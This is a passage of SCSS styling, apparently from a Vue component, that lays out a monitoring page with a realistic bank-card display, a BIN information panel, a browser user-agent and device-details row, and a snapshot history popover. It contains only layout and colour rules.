  .card-info-row {
    display: flex;
    gap: 25px;
    padding: 0 20px 20px;
    align-items: flex-start;
  }

  // 卡片展示区（匹配截图）
  .card-visual-section {
    flex: none;
  }

  .card-img-container {
    position: relative;
    width: 480px;
    height: 280px;
  }

  // 常规样式卡片（完全匹配截图）
  .bank-card-normal {
    width: 480px;
    height: 280px;
    background: #1a1a2e;
    border-radius: 12px;
    padding: 30px;
    color: #fff;
    box-shadow: 0 4px 12px rgba(0, 0, 0, 0.2);

    // 左上角芯片（匹配截图2，对齐左边框）
    .card-chip {
      position: absolute;
      top: 30px;
      left: 30px;
      width: 60px;
      height: 45px;
      background: linear-gradient(145deg, #d4b86a 0%, #f9e272 50%, #b8860b 100%);
      border-radius: 6px;
      display: flex;
      align-items: center;
      justify-content: center;
      img {
        width: 50px;
        height: 35px;
        object-fit: contain;
      }
    }

    // 右上角品牌（匹配截图）
    .card-brand {
      position: absolute;
      top: 30px;
      right: 30px;
      font-size: 24px;
      font-weight: bold;
      color: #fff;
    }

    // 卡号（匹配截图格式+加粗）
    .card-number-display {
      font-family: 'OCR A Std', 'Courier New', monospace;
      font-size: 28px;
      font-weight: 700;
      letter-spacing: 4px;
      margin-top: 100px;
      text-align: left;
    }

    // 底部信息（匹配截图布局）
    .card-footer-info {
      display: flex;
      justify-content: space-between;
      margin-top: 40px;
      font-size: 14px;
      width: 100%;

      .info-block {
        .label {
          display: block;
          font-size: 10px;
          color: #888;
          margin-bottom: 5px;
        }
        .value {
          font-weight: bold;
          letter-spacing: 1px;
        }
      }
    }
  }

  // 精简样式卡片
  .bank-card-simple {
    width: 480px;
    height: 280px;
    background: #f5f5f5;
    border-radius: 12px;
    padding: 30px;
    color: #333;
    box-shadow: 0 4px 12px rgba(0, 0, 0, 0.1);
    .simple-content {
      margin-top: 80px;
      .simple-brand {
        font-size: 20px;
        font-weight: bold;
        margin-bottom: 10px;
      }
      .simple-number {
        font-size: 22px;
        letter-spacing: 2px;
        margin-bottom: 10px;
      }
      .simple-expiry {
        font-size: 16px;
        color: #666;
      }
    }
  }

  // 右侧BIN信息区（匹配截图）
  .bin-info-section {
    flex: none;
    width: 250px;
    display: flex;
    flex-direction: column;
    gap: 15px;
    padding-top: 30px;

    .bin-info-item {
      display: flex;
      gap: 10px;
      .bin-label {
        width: 80px;
        color: #666;
        text-align: right;
        font-size: 14px;
      }
      .bin-value {
        flex: 1;
        color: #333;
        font-weight: 500;
        font-size: 14px;
      }
    }

    .bin-action {
      margin-top: 20px;
      a {
        color: #1890ff;
        text-decoration: underline;
        cursor: pointer;
        font-size: 14px;
      }
    }
  }

  // 浏览器UA + 设备详情（匹配截图）
  .device-info-row {
    margin: 0 20px 20px;
    display: flex;
    flex-direction: column;
    gap: 10px;
    padding: 10px 20px;
    background: #f8f9fa;
    border-radius: 8px;

    .info-item {
      .info-label {
        display: inline-block;
        width: 100px;
        font-weight: bold;
        color: #666;
        font-size: 14px;
      }
      .info-value {
        color: #333;
        font-size: 13px;
        word-break: break-all;
      }
    }
  }
}

/* 银行卡视觉保持深色，不受主题影响以保证仿真度 */
.bank-card-normal {
  background: linear-gradient(135deg, #1e293b 0%, #0f172a 100%) !important;
  box-shadow: 0 10px 30px rgba(0,0,0,0.5) !important;
}

.history-popover {
  padding: 0 !important;

  .popover-content {
    .popover-title {
      background: #1890ff;
      color: #fff;
      padding: 8px 12px;
      font-weight: bold;
      font-size: 13px;
    }

    .pop-snap-item {
      padding: 10px;
      border-bottom: 1px solid #f0f0f0;

      &:last-child {
        border-bottom: none;
      }

      .snap-time {
        font-size: 11px;
        color: #999;
        margin-bottom: 5px;
      }

      .snap-row {
        font-size: 12px;
        margin-bottom: 3px;
        cursor: pointer;

        .k {
          color: #666;
          margin-right: 5px;
        }

        .v {
          color: #333;
          font-weight: 500;
        }

        &:hover .v {
          color: #1890ff;
          text-decoration: underline;
        }
      }
    }

    .empty-text {
      padding: 20px;
      text-align: center;
      color: #ccc;
      font-size: 12px;
    }
  }
}

/* 滚动条美化 */
.monitor-body::-webkit-scrollbar { width: 6px; }
.monitor-body::-webkit-scrollbar-thumb { background: var(--card-border); border-radius: 10px; }
</style>
